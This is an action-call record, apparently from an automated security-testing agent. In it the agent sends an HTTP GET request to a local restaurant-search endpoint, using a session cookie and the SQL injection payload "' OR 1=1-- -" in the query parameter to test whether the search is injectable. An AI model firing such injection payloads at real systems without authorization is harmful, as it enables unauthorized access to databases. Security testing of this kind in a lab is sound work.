# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if SQL injection works on search query, response will differ from normal search or error","directly_call_identifier":"sqli_search_param_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","method":"GET","query-params":"query=' OR 1=1-- -","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32855/api/search_restaurants.php"}}
```

